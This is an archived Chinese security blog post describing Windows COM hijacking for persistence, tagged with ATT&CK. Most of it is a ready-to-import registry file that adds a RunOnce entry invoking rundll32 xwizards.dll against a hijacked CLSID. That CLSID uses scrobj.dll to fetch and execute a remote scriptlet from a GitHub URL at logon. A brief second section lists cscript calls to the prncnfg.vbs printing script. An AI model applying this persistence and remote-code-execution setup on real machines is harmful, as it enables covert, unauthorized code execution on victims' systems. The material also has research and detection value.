---
title: runonce-com-hijacking
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/runonce-com-hijacking.html
published_at: '2019-06-10'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- windows
- ATT&CK
summary: <https://twitter.com/harr0ey/status/1052405330402074624> <https://gist.github.com/homjxi0e/66555fedc78af49635b2e5dfea9dd1ae>
  <https://twitter.com/harr0ey/status...
license: 版权归原作者所有
content_hash: sha256:d6e3b801b7f61751598dca7166b4794f1074924238a35185780c4ed97c8f44c4
---

> **原文标题**：runonce-com-hijacking
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/runonce-com-hijacking.html>
> **发布日期**：2019-06-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/IMG_20181017_121520.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/F8C65C239CD6D13EBF6E936E8ECF7297.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/6B932C450A5633C53CCB205BF5C5E66D.jpg)

<https://twitter.com/harr0ey/status/1052405330402074624>
<https://gist.github.com/homjxi0e/66555fedc78af49635b2e5dfea9dd1ae>

```stylus
Windows Registry Editor Version 5.00

[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce]

[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce\setup]
@="rundll32 xwizards.dll,RunPropertySheet /u {00000001-0000-0000-0000-0000FEEDACDC}"
"COM Hijacking"=""

Windows Registry Editor Version 5.00

[HKEY_CURRENT_USER\Software\Classes\Scripting.Dictionary]
@=""

[HKEY_CURRENT_USER\Software\Classes\Scripting.Dictionary\CLSID]
@="{00000001-0000-0000-0000-0000FEEDACDC}"

[HKEY_CURRENT_USER\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}]
@="Scripting.Dictionary"

[HKEY_CURRENT_USER\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\InprocServer32]
@="C:\\WINDOWS\\system32\\scrobj.dll"
"ThreadingModel"="Apartment"

[HKEY_CURRENT_USER\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\ProgID]
@="Scripting.Dictionary"

[HKEY_CURRENT_USER\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\ScriptletURL]
@="https://raw.githubusercontent.com/api0cradle/LOLBAS/master/OSScripts/Payload/Slmgr_calc.sct"

[HKEY_CURRENT_USER\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\VersionIndependentProgID]
@="Scripting.Dictionary"
```

## 2 prmcnfg.vbs

```stylus
cscript C:\Windows\System32\Printing_Admin_Scripts\zh-CN\prncnfg.vbs /?
cscript C:\Windows\System32\Printing_Admin_Scripts\en-US\prncnfg.vbs /?
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/D8lfnlKUIAYsPBB.jpg)

<https://twitter.com/harr0ey/status/1137443710197817344>
